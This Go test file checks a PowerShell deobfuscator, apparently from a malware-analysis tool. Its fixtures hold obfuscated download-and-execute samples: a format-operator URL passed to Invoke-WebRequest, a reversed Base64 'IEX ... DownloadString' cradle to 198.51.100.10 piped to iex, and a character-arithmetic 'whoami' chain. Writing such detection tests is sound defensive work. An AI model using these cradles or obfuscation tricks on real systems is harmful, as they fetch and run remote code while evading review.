package payload

import (
	"encoding/base64"
	"strings"
	"testing"
)

func TestDeobfuscatePowerShell_FormatOperator(t *testing.T) {
	src := `$u = ("{2}{0}{1}" -f 'example.com','/stage.ps1','https://'); Invoke-WebRequest $u`
	res := DeobfuscatePowerShell(src)
	if !strings.Contains(res.FinalText, "https://example.com/stage.ps1") {
		t.Fatalf("expected folded format URL in FinalText, got %q", res.FinalText)
	}
	if len(res.URLs) == 0 || res.URLs[0] != "https://example.com/stage.ps1" {
		t.Fatalf("expected URL extracted from folded format string, got %v", res.URLs)
	}
}

func TestDeobfuscatePowerShell_ReversedBase64(t *testing.T) {
	plain := "IEX (New-Object Net.WebClient).DownloadString('http://198.51.100.10/p.ps1')"
	b64 := base64.StdEncoding.EncodeToString([]byte(plain))
	rev := reverseASCII(b64)
	src := `$s = '` + rev + `'; $d = ($s[-1..-$s.Length] -join ''); [Text.Encoding]::UTF8.GetString([Convert]::FromBase64String($d)) | iex`
	res := DeobfuscatePowerShell(src)
	found := false
	for _, l := range res.Layers {
		if strings.Contains(l.Output, "http://198.51.100.10/p.ps1") {
			found = true
			break
		}
	}
	if !found {
		t.Fatalf("expected reversed Base64 payload to decode, layers=%+v", res.Layers)
	}
}

func TestDeobfuscatePowerShell_SymbolCounterChar(t *testing.T) {
	// Construct "whoami" using Invoke-Obfuscation style symbol-variable digits 0..9:
	// w=119, h=104, o=111, a=97, m=109, i=105
	src := `${0}=+$(); ${1}=++${0}; ${2}=++${0}; ${3}=++${0}; ${4}=++${0}; ${5}=++${0}; ${6}=++${0}; ${7}=++${0}; ${8}=++${0}; ${9}=++${0}; ${0}=+$(); ` +
		`[char](${1}+${1}+${9}) + [char](${1}+${0}+${4}) + [char](${1}+${1}+${1}) + [char](${9}+${7}) + [char](${1}+${0}+${9}) + [char](${1}+${0}+${5})`
	res := DeobfuscatePowerShell(src)
	found := false
	for _, l := range res.Layers {
		if l.Technique == "ps_symbol_counter_char" && l.Output == "whoami" {
			found = true
			break
		}
	}
	if !found {
		t.Fatalf("expected symbol-counter [char] chain to decode to 'whoami', layers=%+v", res.Layers)
	}
}
